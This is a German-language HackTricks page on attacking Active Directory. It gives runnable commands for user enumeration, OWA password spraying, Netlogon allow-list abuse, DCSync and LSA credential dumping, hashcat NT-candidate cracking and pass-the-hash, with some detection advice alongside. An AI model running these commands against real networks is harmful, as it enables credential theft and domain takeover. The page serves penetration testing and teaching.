# <span class="translation-source-anchor" id="active-directory-methodology"></span>Active-Directory-Methodik

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Grundlegender Überblick

**Active Directory** ist eine grundlegende Technologie, mit der **Netzwerkadministratoren** effizient **Domänen**, **Benutzer** und **Objekte** innerhalb eines Netzwerks erstellen und verwalten können. Es ist auf Skalierbarkeit ausgelegt und ermöglicht es, eine große Anzahl von Benutzern in überschaubare **Gruppen** und **Untergruppen** zu organisieren und gleichzeitig **Zugriffsrechte** auf verschiedenen Ebenen zu kontrollieren.

Die Struktur von **Active Directory** besteht aus drei Hauptebenen: **Domänen**, **Strukturen** und **Gesamtstrukturen**. Eine **Domäne** umfasst eine Sammlung von Objekten wie **Benutzern** oder **Geräten**, die eine gemeinsame Datenbank verwenden. **Strukturen** sind Gruppen solcher Domänen, die durch eine gemeinsame Struktur verbunden sind, und eine **Gesamtstruktur** ist eine Sammlung mehrerer Strukturen, die durch **Vertrauensstellungen** miteinander verbunden sind und die oberste Ebene der Organisationsstruktur bilden. Auf jeder dieser Ebenen lassen sich bestimmte **Zugriffsrechte** und **Kommunikationsrechte** festlegen.

Zu den wichtigsten Konzepten in **Active Directory** gehören:

1. **Verzeichnis** – Enthält alle Informationen zu Active-Directory-Objekten.
2. **Objekt** – Bezeichnet Entitäten im Verzeichnis, darunter **Benutzer**, **Gruppen** oder **freigegebene Ordner**.
3. **Domäne** – Dient als Container für Verzeichnisobjekte. Innerhalb einer **Gesamtstruktur** können mehrere Domänen nebeneinander bestehen, wobei jede ihre eigene Objektsammlung verwaltet.
4. **Struktur** – Eine Gruppe von Domänen, die eine gemeinsame Stammdomäne haben.
5. **Gesamtstruktur** – Die oberste Ebene der Organisationsstruktur in Active Directory. Sie besteht aus mehreren Strukturen, zwischen denen **Vertrauensstellungen** bestehen.

**Active Directory Domain Services (AD DS)** umfasst eine Reihe von Diensten, die für die zentrale Verwaltung und Kommunikation innerhalb eines Netzwerks entscheidend sind. Dazu gehören:

1. **Domänendienste** – Zentralisieren die Datenspeicherung und verwalten die Interaktionen zwischen **Benutzern** und **Domänen**, einschließlich der Funktionen für **Authentifizierung** und **Suche** .
2. **Zertifikatdienste** – Verwalten die Erstellung, Verteilung und Verwaltung sicherer **digitaler Zertifikate**.
3. **Lightweight Directory Services** – Unterstützen verzeichnisbasierte Anwendungen über das **LDAP-Protokoll**.
4. **Verbunddienste für Verzeichnisse** – Bieten **Single Sign-on** , um Benutzer während einer einzelnen Sitzung über mehrere Webanwendungen hinweg zu authentifizieren.
5. **Rechteverwaltung** – Trägt zum Schutz urheberrechtlich geschützten Materials bei, indem dessen unbefugte Verbreitung und Nutzung geregelt wird.
6. **DNS-Dienst** – Entscheidend für die Auflösung von **Domänennamen**.

Eine ausführlichere Erklärung finden Sie hier: [**TechTerms – Definition von Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos-Authentifizierung**

Um zu erfahren, wie man **ein AD angreift** , musst du den **Kerberos-Authentifizierungsprozess** wirklich gut **verstehen** .\
[**Lies diese Seite, wenn du immer noch nicht weißt, wie es funktioniert.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Spickzettel

Du kannst vieles zu [https://wadcoms.github.io/](https://wadcoms.github.io) mitnehmen, um schnell zu sehen, welche Befehle du zum Aufzählen/Ausnutzen eines AD ausführen kannst.

> [!WARNING]
> Die Kerberos-Kommunikation **erfordert normalerweise einen vollständig qualifizierten Domänennamen (FQDN)** , damit der Client ein Ticket für den richtigen SPN erhalten kann. Beim Zugriff auf einen Rechner über seine IP-Adresse wird häufig stattdessen auf NTLM zurückgegriffen.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Active-Directory-Aufklärung (keine Anmeldedaten/Sitzungen)

Wenn du nur Zugriff auf eine AD-Umgebung hast, aber keine Anmeldedaten/Sitzungen besitzt, kannst du:

- **Das Netzwerk einem Pentest unterziehen:**
  - Scanne das Netzwerk, finde Rechner und offene Ports und versuche, **Sicherheitslücken auszunutzen** oder **Anmeldedaten auszulesen** (zum Beispiel [können Drucker sehr interessante Ziele sein](ad-information-in-printers.md)).
  - Die DNS-Aufzählung kann Informationen über wichtige Server in der Domäne liefern, etwa Webserver, Drucker, Freigaben, VPN, Medienserver usw.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Sieh dir die allgemeine [**Pentesting-Methodik**](../../generic-methodologies-and-resources/pentesting-methodology.md) an, um weitere Informationen dazu zu erhalten, wie das geht.
- **Prüfe SMB-Dienste auf Null- und Gastzugriff** (dies funktioniert nicht bei modernen Windows-Versionen):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Eine ausführlichere Anleitung zur Aufzählung eines SMB-Servers findest du hier:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **LDAP aufzählen**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Eine ausführlichere Anleitung zur LDAP-Aufzählung findest du hier (achte besonders auf den **anonymen Zugriff**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Das Netzwerk vergiften**
  - Anmeldedaten sammeln, indem du [**Dienste mit Responder imitierst**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Zugriff auf Hosts erhalten, indem du [**den Relay-Angriff ausnutzt**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Anmeldedaten sammeln, indem du **gefälschte** [**UPnP-Dienste mit evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856) bereitstellst
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Extrahiere Benutzernamen/Namen aus internen Dokumenten, sozialen Medien und Diensten (hauptsächlich Websites) innerhalb der Domänenumgebungen sowie aus öffentlich zugänglichen Quellen.
  - Wenn du die vollständigen Namen von Unternehmensmitarbeitern findest, kannst du verschiedene AD-**Benutzernamenskonventionen (**[**lies dies**](https://activedirectorypro.com/active-directory-user-naming-convention/)) ausprobieren. Die häufigsten Konventionen sind: _VornameNachname_, _Vorname.Nachname_, _VorNach_ (jeweils 3 Buchstaben), _Vor.Nach_, _VNachname_, _V.Nachname_, _NachnameVorname_, _Nachname.Vorname_, _NachnameV_, _Nachname.V_, 3 _zufällige Buchstaben und 3 zufällige Zahlen_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Benutzeraufzählung

- **Anonyme SMB-/LDAP-Aufzählung:** Siehe die Seiten zu [**SMB-Pentests**](../../network-services-pentesting/pentesting-smb/index.html) und [**LDAP-Pentests**](../../network-services-pentesting/pentesting-ldap.md).
- **Kerbrute-Aufzählung**: Wenn ein **ungültiger Benutzername angefordert wird** , antwortet der Server mit dem **Kerberos-Fehlercode** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, wodurch sich feststellen lässt, dass der Benutzername ungültig war. Bei **gültigen Benutzernamen** antwortet der Server entweder mit dem **TGT in einer AS-REP** -Antwort oder mit dem Fehler _KRB5KDC_ERR_PREAUTH_REQUIRED_, was darauf hinweist, dass der Benutzer eine Präauthentifizierung durchführen muss.
- **Keine Authentifizierung über MS-NRPC**: Verwendung der Authentifizierungsstufe 1 (keine Authentifizierung) über die MS-NRPC-Schnittstelle (Netlogon) auf Domänencontrollern. Die Methode ruft nach dem Binden an die MS-NRPC-Schnittstelle die Funktion `DsrGetDcNameEx2` auf, um ohne Anmeldedaten zu prüfen, ob der Benutzer oder Computer existiert. Das Tool [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) implementiert diese Art der Aufzählung. Die Forschungsergebnisse finden Sie [hier](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA-Server (Outlook Web Access)**

Wenn Sie einen dieser Server im Netzwerk gefunden haben, können Sie auch eine **Benutzeraufzählung gegen ihn durchführen**. Sie könnten beispielsweise das Tool [**MailSniper**](https://github.com/dafthack/MailSniper) verwenden:

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Listen mit Benutzernamen finden Sie in [**diesem GitHub-Repository**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) und in diesem ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Allerdings sollten Sie aus dem Aufklärungsschritt, den Sie vor diesem Schritt durchgeführt haben sollten, bereits die **Namen der Mitarbeiter des Unternehmens** kennen. Mit Vor- und Nachnamen könnten Sie das Skript [**namemash.py**](https://gist.github.com/superkojiman/11076951) verwenden, um mögliche gültige Benutzernamen zu generieren.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Missbrauch der Netlogon-Allowlist für anfällige Kanäle (Onelogon)

Selbst wenn **Zerologon** auf dem DC behoben wurde, können explizit auf die Allowlist gesetzte Konten weiterhin dem **veralteten/anfälligen Verhalten des sicheren Netlogon-Kanals** ausgesetzt sein. Die riskante Konfiguration ist die GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** oder der entsprechende Registrierungswert **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Bei diesem Wert handelt es sich um einen **SDDL-Sicherheitsdeskriptor** (siehe [Sicherheitsdeskriptoren](security-descriptors.md)). Jedes Konto oder jede Gruppe, dem bzw. der der entsprechende ACE in der DACL gewährt wird, kann angegriffen werden. Beispielsweise setzt `O:BAG:BAD:(A;;RC;;;WD)` effektiv **Everyone** auf die Allowlist.

Praktischer Ablauf für Operatoren:

1. **Allowlist-Prinzipale identifizieren** , indem sowohl **SYSVOL/GPO** als auch die **Live-Registrierung des DCs** geprüft werden.
2. **SIDs auflösen** , die in der SDDL gefunden wurden, und sie realen AD-Benutzern bzw. -Computern zuordnen. Dabei **DC-Computerkonten**, **Vertrauenskonten** und andere privilegierte Computer priorisieren.
3. Wiederholt versuchen, sich als das Konto auf der Allowlist über **MS-NRPC/Netlogon zu authentifizieren** .
4. Nach einem erfolgreichen Versuch das **Festlegen des Netlogon-Passworts** missbrauchen, um das Passwort des Zielkontos zurückzusetzen (der öffentliche PoC setzt es auf eine leere Zeichenfolge).<sup>[[9]](#references)[[10]](#references)</sup>

Beispiele für eine schnelle Triage bzw. ein Labor aus dem öffentlichen Artefakt:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- Der **Scanner** ist nützlich, weil die wirksame Allowlist in **SYSVOL**, in der **Registrierung** oder in beiden vorhanden sein kann.
- Der Exploit-Pfad selbst ist wichtig, weil er **keine Domänenadministratorrechte erfordert** , sobald ein verwundbares Konto identifiziert wurde.
- Die Kompromittierung eines **Computerkontos eines Domänencontrollers** wie `DC$` ist besonders gefährlich, da das Zurücksetzen dieses Passworts unmittelbar weiterreichende Wege zur **Übernahme von Active Directory** eröffnen kann.
- Die **Machbarkeit eines Brute-Force-Angriffs** hängt vom Modus ab: Das öffentliche Artefakt beschreibt einen Meet-in-the-Middle-Ansatz, einen **24-Bit** -Brute-Force-Angriff, wenn ein weiteres Computerkonto verfügbar ist, sowie langsamere **32-Bit** -Varianten.

Hinweise zur Erkennung und Härtung:

- Überprüfen Sie die Allowlist-Richtlinie und entfernen Sie alles außer ausdrücklich erforderlichen, temporären Kompatibilitätsausnahmen.
- Überwachen Sie die **System** -Ereignisse **5827/5828/5829/5830/5831** auf DCs, um zu erkennen, wenn verwundbare Netlogon-Verbindungen durch die Richtlinie abgewiesen, festgestellt oder ausdrücklich zugelassen werden.
- Betrachten Sie Konten in `VulnerableChannelAllowList` als **hochriskant** , bis die Abhängigkeit von veralteten Systemen beseitigt ist.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Einen oder mehrere Benutzernamen kennen

Okay, du weißt also bereits, dass du einen gültigen Benutzernamen hast, aber keine Passwörter ... Dann probiere Folgendes:

- [**ASREPRoast**](asreproast.md): Wenn ein Benutzer das Attribut _DONT_REQ_PREAUTH_ **nicht besitzt** , kannst du für diesen Benutzer eine **AS_REP-Nachricht anfordern** , die Daten enthält, die mit einem aus dem Passwort des Benutzers abgeleiteten Schlüssel verschlüsselt sind.
- [**Password Spraying**](password-spraying.md): Probieren wir bei jedem der gefundenen Benutzer die **häufigsten Passwörter** aus; vielleicht verwendet jemand ein schwaches Passwort (beachte die Passwortrichtlinie!).
  - Beachte, dass du auch **OWA-Server mit Password Spraying testen** kannst, um Zugriff auf die Mailserver der Benutzer zu erhalten.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR-/NBT-NS-Poisoning

Möglicherweise kannst du einige Challenge-**Hashes** **erhalten** , um sie zu knacken, indem du einige Protokolle des **Netzwerks** **vergiftest** :


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### NTLM-Relay

Die Aufzählung von Active Directory liefert Benutzernamen, E-Mail-Kennungen und Namensmuster, mögliche Hosts sowie Dienste, zu deren Authentifizierung man sie zwingen kann. Nutze diesen Kontext, um geeignete NTLM-[**Relay-Angriffe**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) und potenzielle Wege in die AD-Umgebung zu identifizieren.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExec: Workspace-basierte Aufklärung und Überprüfung der Relay-Sicherheitslage

- Verwende **`nxcdb`-Workspaces** , um den Status der AD-Aufklärung für jeden Auftrag getrennt zu verwalten: `workspace create <name>` erstellt SQLite-Datenbanken pro Protokoll unter `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap usw.). Wechsle die Ansichten mit `proto smb|mssql|winrm` und liste gesammelte Geheimnisse mit `creds` auf. Lösche vertrauliche Daten anschließend manuell: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Eine schnelle Subnetzerkennung mit **`netexec smb <cidr>`** zeigt **Domäne**, **OS-Build**, **Anforderungen an SMB-Signierung** und **Null Auth**. Mitglieder mit `(signing:False)` sind **anfällig für Relay-Angriffe**, während DCs häufig Signierung voraussetzen.
- Generieren Sie **Hostnamen in /etc/hosts** direkt aus der NetExec-Ausgabe, um das Targeting zu erleichtern:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Wenn **SMB-Relay zum DC durch Signierung blockiert ist** , prüfen Sie trotzdem die **LDAP** -Konfiguration: `netexec ldap <dc>` weist auf `(signing:None)` / schwaches Channel Binding hin. Ein DC, bei dem SMB-Signierung erforderlich, LDAP-Signierung jedoch deaktiviert ist, bleibt ein geeignetes Ziel für **Relay-Angriffe auf LDAP** , etwa für **SPN-loses RBCD**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Clientseitige Drucker-Anmeldedatenlecks → Validierung von Domänenanmeldedaten in großem Umfang

- Drucker-Weboberflächen **betten mitunter maskierte Admin-Passwörter in HTML ein**. Ein Blick in den Quelltext oder die Entwicklertools kann Klartext offenlegen (z. B. `<input value="<password>">`), wodurch ein Zugriff per Basic-Authentifizierung auf Scan- und Druck-Repositorys möglich wird.
- Abgerufene Druckaufträge können **Onboarding-Dokumente im Klartext** mit Passwörtern einzelner Benutzer enthalten. Achten Sie beim Testen auf die Zuordnung:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>NTLM-Zugangsdaten abgreifen

Wenn Sie mit dem **anonymen oder Gastbenutzer** auf **andere PCs oder Freigaben zugreifen** können, könnten Sie **Dateien platzieren** (z. B. eine SCF-Datei), die bei einem Zugriff **eine NTLM-Authentifizierung bei Ihnen auslösen** , sodass Sie die **NTLM-Challenge** **stehlen** können, um sie zu knacken:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Hash Shucking und NT-Kandidatenangriffe

Beim **Hash Shucking** wird jeder NT-Hash, den Sie bereits besitzen, als mögliches Passwort für andere, langsamere Formate verwendet, deren Schlüsselmaterial direkt aus dem NT-Hash abgeleitet wird. Anstatt lange Passphrasen in Kerberos-RC4-Tickets, NetNTLM-Challenges oder zwischengespeicherten Anmeldedaten per Brute-Force anzugreifen, übergeben Sie die NT-Hashes an Hashcats NT-Kandidatenmodi. So lässt sich die Wiederverwendung von Passwörtern überprüfen, ohne jemals den Klartext zu kennen. Besonders wirkungsvoll ist das nach einer Kompromittierung der Domäne, wenn Sie Tausende aktuelle und frühere NT-Hashes sammeln können.<sup>[[5]](#references)</sup>

Verwenden Sie Shucking, wenn:

- Sie über einen NT-Hashbestand aus DCSync, SAM-/SECURITY-Dumps oder Anmeldedatentresoren verfügen und die Wiederverwendung in anderen Domänen oder Gesamtstrukturen testen möchten.
- Sie RC4-basiertes Kerberos-Material (`$krb5tgs$23$`, `$krb5asrep$23$`), NetNTLM-Antworten oder DCC-/DCC2-Blobs erfassen.
- Sie die Wiederverwendung langer, nicht zu knackender Passphrasen schnell nachweisen und unmittelbar per Pass-the-Hash weitergehen möchten.

Die Technik **funktioniert nicht** bei Verschlüsselungstypen, deren Schlüssel nicht dem NT-Hash entsprechen (z. B. Kerberos-Etypes 17/18 AES). Erzwingt eine Domäne ausschließlich AES, müssen Sie auf die üblichen Passwortmodi zurückgreifen.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Einen NT-Hashbestand aufbauen

- **DCSync/NTDS** – Verwenden Sie `secretsdump.py` mit dem Verlauf, um möglichst viele NT-Hashes (einschließlich ihrer früheren Werte) abzurufen:

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Verlaufseinträge erweitern den Kandidatenpool erheblich, da Microsoft bis zu 24 frühere Hashes pro Konto speichern kann. Weitere Möglichkeiten zum Sammeln von NTDS-Geheimnissen finden Sie hier:

{{#ref}}
dcsync.md
{{#endref}}

- **Cache-Dumps von Endpunkten** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (oder Mimikatz `lsadump::sam /patch`) extrahiert lokale SAM-/SECURITY-Daten und zwischengespeicherte Domänenanmeldungen (DCC/DCC2). Entfernen Sie Duplikate und fügen Sie diese Hashes derselben Liste `nt_candidates.txt` hinzu.
- **Metadaten nachverfolgen** – Speichern Sie den Benutzernamen und die Domäne, zu denen jeder Hash gehört (auch wenn die Wortliste nur Hexadezimalwerte enthält). Anhand übereinstimmender Hashes erkennen Sie sofort, welcher Prinzipal ein Passwort wiederverwendet, sobald Hashcat den passenden Kandidaten ausgibt.
- Bevorzugen Sie Kandidaten aus derselben oder einer vertrauenswürdigen Gesamtstruktur; so ist die Wahrscheinlichkeit einer Übereinstimmung beim Shucking am größten.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat-Modi für NT-Kandidaten

| Hash-Typ                                | Passwortmodus | NT-Kandidatenmodus |
| ---------------------------------------- | ------------- | ----------------- |
| Domänenzwischengespeicherte Anmeldedaten (DCC)          | 1100          | 31500             |
| Domänenzwischengespeicherte Anmeldedaten 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ-Pre-Auth      | 7500          | _N/A_             |
| Kerberos 5-Verschlüsselungstyp 23 TGS-REP (Kerberoasting) | 13100         | 35300             |
| Kerberos 5-Verschlüsselungstyp 23 AS-REP               | 18200         | 35400             |

Notes:

- NT-Kandidaten-Eingaben **müssen unveränderte NT-Hashes mit 32 Hex-Zeichen bleiben**. Deaktivieren Sie Regel-Engines (kein `-r`, keine Hybridmodi), da Änderungen das Schlüsselmaterial der Kandidaten verfälschen.
- Diese Modi sind nicht grundsätzlich schneller, aber der NTLM-Schlüsselraum (~30.000 MH/s auf einem M3 Max) ist etwa 100-mal schneller als Kerberos RC4 (~300 MH/s). Eine kuratierte NT-Liste zu testen ist deutlich günstiger, als den gesamten Passwortbereich im langsameren Format zu durchsuchen.
- Verwenden Sie immer den **aktuellsten Hashcat-Build** (`git clone https://github.com/hashcat/hashcat && make install`), da die Modi 31500/31600/35300/35400 erst vor Kurzem veröffentlicht wurden.<sup>[[7]](#references)</sup>
- Derzeit gibt es keinen NT-Modus für AS-REQ Pre-Auth, und AES-Etypes (19600/19700) erfordern das Klartextpasswort, da ihre Schlüssel über PBKDF2 aus UTF-16LE-Passwörtern abgeleitet werden, nicht aus rohen NT-Hashes.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Beispiel – Kerberoast RC4 (Modus 35300)

1. Erfassen Sie mit einem Benutzer mit geringen Berechtigungen ein RC4-TGS für einen Ziel-SPN (Details finden Sie auf der Kerberoast-Seite):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Knacken Sie das Ticket mit Ihrer NT-Liste:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat leitet den RC4-Schlüssel aus jedem NT-Kandidaten ab und überprüft den `$krb5tgs$23$...`-Blob. Ein Treffer bestätigt, dass das Dienstkonto einen Ihrer vorhandenen NT-Hashes verwendet.

3. Wechseln Sie sofort zu PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Bei Bedarf können Sie den Klartext später optional mit `hashcat -m 1000 <matched_hash> wordlists/` wiederherstellen.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Beispiel – zwischengespeicherte Anmeldedaten (Modus 31600)

1. Sichern Sie die zwischengespeicherten Anmeldedaten von einem kompromittierten Arbeitsplatzrechner:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Kopieren Sie die DCC2-Zeile des interessanten Domänenbenutzers in `dcc2_highpriv.txt` und knacken Sie sie:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Ein erfolgreicher Treffer ergibt den NT-Hash, der bereits in deiner Liste steht, und beweist damit, dass der zwischengespeicherte Benutzer dasselbe Passwort wiederverwendet. Verwende ihn direkt für PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) oder knacke ihn im schnellen NTLM-Modus per Brute-Force, um den Klartext wiederherzustellen.

Der exakt gleiche Ablauf gilt für NetNTLM-Challenge-Responses (`-m 27000/27100`) und DCC (`-m 31500`). Sobald ein Treffer gefunden wurde, kannst du Relay, SMB/WMI/WinRM-PtH starten oder den NT-Hash offline erneut mit Masken/Regeln knacken.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Active Directory MIT Zugangsdaten/Session enumerieren

Für diese Phase musst du die **Zugangsdaten oder eine Session eines gültigen Domänenkontos kompromittiert haben.** Wenn du über gültige Zugangsdaten oder eine Shell als Domänenbenutzer verfügst, **solltest du bedenken, dass die zuvor genannten Optionen weiterhin zum Kompromittieren anderer Benutzer zur Verfügung stehen**.

Bevor du mit der authentifizierten Enumeration beginnst, solltest du das **Kerberos-Double-Hop-Problem** verstehen.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Aufzählung

Ein Konto zu kompromittieren ist ein **wichtiger Schritt bei der Bewertung der Domäne**, denn dadurch wird die authentifizierte **Active-Directory-Enumeration** ermöglicht:

Bei [**ASREPRoast**](asreproast.md) kannst du nun alle potenziell verwundbaren Benutzer finden, und bei [**Password Spraying**](password-spraying.md) erhältst du eine **Liste aller Benutzernamen** und kannst das Passwort des kompromittierten Kontos, leere Passwörter und neue vielversprechende Passwörter ausprobieren.

- Du könntest die [**CMD für eine grundlegende Aufklärung verwenden**](../basic-cmd-for-pentesters.md#domain-info)
- Du kannst auch [**PowerShell zur Aufklärung verwenden**](../basic-powershell-for-pentesters/index.html), was unauffälliger ist
- Du kannst auch [**PowerView verwenden**](../basic-powershell-for-pentesters/powerview.md), um detailliertere Informationen abzurufen
- Ein weiteres großartiges Tool zur Aufklärung in einem Active Directory ist [**BloodHound**](bloodhound.md). Es ist **nicht besonders unauffällig** (je nach verwendeten Erfassungsmethoden), aber **wenn dir das egal ist** , solltest du es unbedingt ausprobieren. Finde heraus, bei welchen Benutzern RDP möglich ist, ermittle Pfade zu anderen Gruppen usw.
  - **Weitere automatisierte Tools zur AD-Aufzählung sind:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**DNS-Einträge des AD**](ad-dns-records.md), da sie interessante Informationen enthalten können.
- Ein **Tool mit grafischer Benutzeroberfläche** , mit dem du das Verzeichnis enumerieren kannst, ist **AdExplorer.exe** aus der **SysInternal** -Suite.
- Du kannst auch mit **ldapsearch** die LDAP-Datenbank nach Zugangsdaten in den Feldern _userPassword_ und _unixUserPassword_ durchsuchen oder sogar in den Notizen _description_ und _info_ von Benutzern suchen. Ein unbeschrifteter, passwortähnlicher Wert in _info_ ist zunächst nur ein möglicher Kandidat: Prüfe seinen Zweck und seine Gültigkeit separat und gib den Inhalt von Notizen bei der routinemäßigen Enumeration nicht aus. Weitere Methoden findest du unter [Password in AD User comment on PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment).
- Überprüfe bei entsprechender Berechtigung die **zugänglichen** Domänenanmeldungs- und Laufwerkszuordnungsskripte unter `\\<dc>\NETLOGON` oder `\\<dc>\SYSVOL\<domain>\scripts`. [Microsoft dokumentiert](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) die Funktion der NETLOGON-Freigabe als Verzeichnis für Skripte. Liste zuerst die Namen auf und untersuche anschließend nur relevante, lesbare Skripte innerhalb eines Größenlimits. Gib bei der routinemäßigen Enumeration nicht eine ganze Freigabe aus und zeige keine Zugangsdaten an. Ein PowerShell-Aufruf von [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) schützt **nicht** vor einem als Klartext im Skript gespeicherten Passwort. Der Aufruf allein beweist nicht, dass ein Geheimnis fest codiert ist: Verfolge seine tatsächliche Eingabe und überprüfe anschließend separat das Konto, die Gültigkeit der Zugangsdaten und die Berechtigungen. Ein Domänenskript dient der Überprüfung entfernter Freigaben und ist von der lokalen Host-Aufzählung getrennt.
- Wenn du **Linux** verwendest, kannst du die Domäne auch mit [**pywerview**](https://github.com/the-useless-one/pywerview) aufzählen.
